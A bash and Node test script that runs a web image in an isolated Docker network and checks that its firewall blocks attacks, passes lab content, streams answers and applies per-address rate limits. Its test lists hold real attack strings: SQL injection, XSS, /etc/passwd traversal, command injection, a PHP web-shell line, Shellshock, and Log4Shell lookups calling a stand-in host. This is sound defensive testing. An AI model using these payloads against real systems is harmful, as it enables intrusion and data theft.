#!/bin/bash
# Checks the firewall and the rate limits of a web image, in a network of its own with no way out, against a
# stand-in for the API. Usage: check-waf.sh <web image>
set -euo pipefail
image=${1:?Usage: check-waf.sh <web image>}
net=onl-waf-$$
docker network create --internal "$net" >/dev/null
cleanup() {
  if [[ $1 != 0 ]]; then
    # Keep counts only. The test deliberately sends private headers and form fields.
    docker logs "$net-web" 2>&1 | awk '
      /upstream prematurely closed/ {closed++}
      /reset by peer/ {reset++}
      /Connection refused/ {refused++}
      /too many open files|Too many open files/ {files++}
      /worker_connections are not enough/ {workers++}
      END {printf "Proxy errors: closed=%d reset=%d refused=%d files=%d connections=%d\n", closed,reset,refused,files,workers}
    ' >&2 || true
  fi
  docker rm -fv "$net-web" "$net-api" >/dev/null 2>&1 || true
  docker network rm "$net" >/dev/null
}
trap 'cleanup "$?"' EXIT
# Nginx pools upstream sockets for up to 60 seconds. Keep the stand-in alive
# longer than that across the static page tests, like the actual API.
docker run -d --network "$net" --name "$net-api" --network-alias api node:22-alpine node -e '
require("http").createServer({keepAliveTimeout:120000},(q,r)=>{
  let size=0; q.on("data",(d)=>size+=d.length).on("end",()=>{
    if(q.url.startsWith("/api/v1/ai/chat")){ r.writeHead(200,{"content-type":"text/event-stream","x-accel-buffering":"no"}); let n=0; const t=setInterval(()=>{r.write("data: {\"t\":\"x\"}\n\n"); if(++n===4){clearInterval(t);r.end()}},250); return }
    r.writeHead(200,{"content-type":"application/json"}); r.end(JSON.stringify({size,method:q.method,ip:q.headers["x-forwarded-for"]}))
  })
}).listen(5080)' >/dev/null
docker run -d --network "$net" --name "$net-web" --network-alias web "$image" >/dev/null
for i in $(seq 1 30); do
  if docker exec "$net-web" wget -q -O /dev/null http://127.0.0.1/api/v1/health 2>/dev/null; then break; fi
  if ((i == 30)); then echo 'Test proxy did not reach its API within 30 seconds.' >&2; exit 1; fi
  sleep 1
done
docker exec "$net-web" nginx -t 2>&1 | tail -1
docker run --rm -i --network "$net" node:22-alpine node --input-type=module <<'NODE'
import assert from 'node:assert/strict';
let last = 9;
const from = () => `203.0.113.${++last % 250}`;
// Host names the site, as the proxy in front does: fetch cannot set it, a plain request can.
import http from 'node:http';
const ask = (path, { method = 'GET', headers = {}, body, ip = from() } = {}) => new Promise((ok, bad) => {
  const q = http.request({ host: 'web', path, method, headers: { host: 'onenetlab.com', 'user-agent': 'Mozilla/5.0', accept: '*/*', 'x-forwarded-for': ip, ...headers, ...(body ? { 'content-length': Buffer.byteLength(body) } : {}) } }, (r) => {
    const parts = []; r.on('data', (d) => parts.push([Date.now(), d])).on('end', () => ok({ status: r.statusCode, headers: r.headers, text: Buffer.concat(parts.map((p) => p[1])).toString(), parts }));
  }).on('error', bad);
  q.end(body);
});
const json = (path, value, more = {}) => ask(path, { method: 'POST', body: JSON.stringify(value), ...more, headers: { 'content-type': 'application/json', ...more.headers } });

// Attacks are refused.
const attacks = [
  "/api/v1/labs?q=1'%20OR%20'1'='1'%20--%20", '/api/v1/labs?id=1%20UNION%20SELECT%20username,password%20FROM%20users--',
  '/labs?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E', '/?x=%3Cimg%20src=x%20onerror=alert(1)%3E',
  '/api/v1/textbooks/..%2f..%2f..%2fetc%2fpasswd', '/?file=../../../../etc/passwd', '/?cmd=;cat%20/etc/passwd', '/?u=$%7Bjndi:ldap://evil.test/a%7D',
  '/.env', '/.git/config',
];
for (const path of attacks) assert.equal((await ask(path)).status, 403, path);
assert.equal((await ask('/', { headers: { 'user-agent': 'sqlmap/1.8' } })).status, 403, 'scanner');
// An address without parameters skips some rules, but not when a header is unusual.
const hidden = [{ 'user-agent': '${jndi:ldap://evil.test/a}' }, { 'x-api-version': '${jndi:ldap://evil.test/a}' }, { referer: 'https://a.test/<script>alert(1)</script>' }, { cookie: "id=1' UNION SELECT password FROM users--" }, { 'user-agent': '() { :; }; /bin/bash -c id' }];
for (const headers of hidden) for (const path of ['/', '/api/v1/labs']) assert.equal((await ask(path, { headers })).status, 403, JSON.stringify(headers));
assert.equal((await ask('/', { headers: { 'user-agent': '${jndi:ldap://evil.test/a}', referer: 'https://onenetlab.com/' } })).status, 403, 'one ordinary header does not vouch for another');
assert.equal((await json('/api/v1/auth/login', { email: "a' OR 1=1 UNION SELECT * FROM users --", password: 'x' })).status, 403, 'SQL in a sign-in form');
console.log(`${attacks.length + 3 + 2 * hidden.length} attacks refused.`);

// Lessons are full of things that look like attacks. They pass.
const ios = "conf t\nip access-list extended WEB\n permit tcp any host 10.0.0.1 eq www\nend\ncopy running-config tftp://10.0.0.9/../r1.cfg";
const nasty = `<script>alert(1)</script>\n<?php system($_GET['c']); ?>\nSELECT * FROM users WHERE id=1 OR 1=1; cat /etc/passwd | sh\n${ios}`;
const fine = [
  ['question to Nori', () => json('/api/v1/ai/chat', { question: nasty, context: nasty }, { headers: { authorization: "Bearer SECRET-TOKEN' OR 1=1 --", 'x-llm-api-key': "SECRET-APIKEY' UNION SELECT 1 --" } })],
  ['lab of 16 MB', () => json('/api/v1/my-labs', { data: nasty.repeat(Math.ceil(16e6 / nasty.length)) })],
  ['PUT', () => json('/api/v1/my-labs/1', { data: nasty }, { method: 'PUT' })],
  ['DELETE', () => ask('/api/v1/my-labs/1', { method: 'DELETE' })],
  ['a strong password', () => json('/api/v1/auth/login', { email: 'an.nguyen@example.com', password: "SECRET-PASSWORD' OR 1=1; <script>" })],
  ['a name with accents', () => json('/api/v1/auth/register', { email: 'b@example.com', password: 'Abcd1234!', displayName: "Nguyễn Văn O'Brien", acceptTerms: true })],
  ['return from Google', () => ask('/api/v1/auth/google/callback?state=abc.def-ghi&code=4%2F0SECRETCODE_x&scope=email+profile+openid+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fuserinfo.email+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fuserinfo.profile&authuser=0&prompt=consent&hd=onenetlab.com')],
  ['start of Google sign-in', () => ask('/api/v1/auth/google/start?returnTo=%23%2Flabs%2Fospf-single-area%3Ftab%3D1')],
  ['a page of the book', () => ask('/api/v1/textbooks/ONL-1-01-en.pdf', { headers: { range: 'bytes=0-65535' } })],
  ['home', () => ask('/')], ['a lab page', () => ask('/en/labs/router-basics')], ['sitemap', () => ask('/sitemap.xml')],
  ['search from Google', () => ask('/labs?utm_source=google&gclid=EAIaIQobChMI-x_y', { headers: { referer: 'https://www.google.com/' } })],
];
for (const [name, run] of fine) { const r = await run(); assert.equal(r.status, 200, `${name}: ${r.status}`); }
const big = JSON.parse((await json('/api/v1/my-labs', { data: 'x'.repeat(16e6) })).text); assert.ok(big.size > 16e6);
console.log(`${fine.length + 1} ordinary requests passed.`);

const stream = await json('/api/v1/ai/chat', { question: 'x' });
assert.ok(stream.parts.length >= 3 && stream.parts.at(-1)[0] - stream.parts[0][0] > 400, 'the answer has to arrive in pieces');
assert.equal(JSON.parse((await ask('/api/v1/health', { ip: '198.51.100.20' })).text).ip, '198.51.100.20');
// Whoever forges the header only adds a name in front; the last one is written by our own proxy.
assert.equal(JSON.parse((await ask('/api/v1/health', { ip: '1.2.3.4, 198.51.100.20' })).text).ip, '198.51.100.20');
console.log('Answers stream, and the API sees the address of the visitor.');

// One address floods the API; another one works as if nothing happened.
const count = (all) => all.reduce((n, r) => ({ ...n, [r.status]: (n[r.status] ?? 0) + 1 }), {});
const [flood, other] = await Promise.all([
  Promise.all(Array.from({ length: 3000 }, () => ask('/api/v1/health', { ip: '198.51.100.66' }).catch(() => ({ status: 'closed' })))),
  (async () => { const all = []; for (let i = 0; i < 20; i++) { all.push(await ask('/api/v1/health', { ip: '198.51.100.77' })); await new Promise((r) => setTimeout(r, 40)); } return all; })(),
]);
console.log('3000 requests from one address:', count(flood), '- another address meanwhile:', count(other));
assert.ok((count(flood)[429] ?? 0) > 1500); assert.deepEqual(count(other), { 200: 20 });
const logins = count(await Promise.all(Array.from({ length: 90 }, () => json('/api/v1/auth/login', { email: 'a@b.co', password: 'x' }, { ip: '198.51.100.88' }))));
console.log('90 sign-ins from one address:', logins); assert.ok(logins[429] >= 40);
// The files of the build are sent without the firewall: only files, only by reading, and no way out of the folder.
for (const [path, want] of [['/assets/.env', [403, 404]], ['/assets/../.env', [403]], ['/assets/%2e%2e/.git/config', [403]], ['/assets/..%2f..%2f..%2fetc%2fpasswd', [400, 403]], ['/assets/', [403, 404]], ["/assets/?q=1'%20OR%20'1'='1", [403, 404]]]) {
  const r = await ask(path); assert.ok(want.includes(r.status) && !/root:|SECRET/.test(r.text), `${path}: ${r.status}`);
}
const page = await ask('/');
const home = page.text;
const connect = page.headers['content-security-policy'].split(';').map(s => s.trim()).find(s => s.startsWith('connect-src '));
assert.ok(connect?.split(/\s+/).includes('https://analytics.google.com/g/collect'), 'GA4 page views must reach the bare collector host');
const asset = home.match(/\/assets\/[\w.-]+\.js/)[0];
assert.equal((await ask(asset, { method: 'POST', body: 'x' })).status, 405);
const sent = await ask(asset);
assert.equal(sent.status, 200); assert.match(sent.headers['cache-control'], /immutable/); assert.ok(sent.headers['content-security-policy'] && sent.headers['x-content-type-options']);

// A class of sixty opens the site in the same moment, all behind the address of their school: 40 files of the build
// each and a few others, six at a time in every browser.
const visit = async () => {
  const todo = ['/', '/boot.js', '/ONL_LOGO.png', '/nori.svg', ...Array(40).fill(asset)]; const got = [];
  await Promise.all(Array.from({ length: 6 }, async () => { for (let p; (p = todo.shift()); ) got.push(await ask(p, { ip: '198.51.100.111' }).catch(() => ({ status: 'closed' }))); }));
  return got;
};
const school = count((await Promise.all(Array.from({ length: 60 }, visit))).flat());
console.log('A class of 60 behind one address:', school); assert.deepEqual(school, { 200: 60 * 44 });
// The same class signed in: every page asks the API several times, all in one moment.
const signedIn = count((await Promise.all(Array.from({ length: 60 }, () => Promise.all(['auth/me', 'progress', 'my-labs', 'exam-attempts', 'ai/status', 'site'].map((p) => ask(`/api/v1/${p}`, { ip: '198.51.100.133' })))))).flat());
console.log('A signed-in class of 60, six API requests each at once:', signedIn); assert.deepEqual(signedIn, { 200: 360 });
// Forty of them ask Nori, and each question comes back with what was tried.
const nori = count((await Promise.all(Array.from({ length: 40 }, async () => [await json('/api/v1/ai/chat', { question: 'x' }, { ip: '198.51.100.144' }), await json('/api/v1/ai/chat/abc', { result: nasty }, { ip: '198.51.100.144' }), await json('/api/v1/ai/chat/abc', { result: nasty, check: true }, { ip: '198.51.100.144' })]))).flat());
console.log('Forty questions to Nori at once, three rounds each:', nori); assert.deepEqual(nori, { 200: 120 });
// Pages still have a limit of their own.
const pages = count(await Promise.all(Array.from({ length: 1500 }, () => ask('/sitemap.xml', { ip: '198.51.100.122' }).catch(() => ({ status: 'closed' })))));
console.log('1500 pages for one address:', pages); assert.ok((pages[429] ?? 0) > 300);
const class40 = count(await Promise.all(Array.from({ length: 90 }, () => ask('/nori.svg', { ip: '198.51.100.99' }))));
console.log('Static requests from another class:', class40); assert.deepEqual(class40, { 200: 90 });
// The proxy did not name the visitor: no shared limit for everybody.
const unknown = count(await Promise.all(Array.from({ length: 90 }, () => json('/api/v1/auth/login', { email: 'a@b.co', password: 'x' }, { ip: '172.20.0.1' }))));
console.log('Unnamed visitors through the test proxy:', unknown); assert.deepEqual(unknown, { 200: 90 });
NODE
log=$(docker logs "$net-web" 2>&1)
grep -c '"ruleId"' <<<"$log" | sed 's/^/Log entries with a rule: /'
if grep -qE 'SECRET-?(TOKEN|APIKEY|PASSWORD|CODE)' <<<"$log"; then echo 'A secret is in the log of the web container.' >&2; grep -oE '.{60}SECRET-?(TOKEN|APIKEY|PASSWORD|CODE)' <<<"$log" | head -5 >&2; exit 1; fi
echo 'No password, key or sign-in code in the log.'
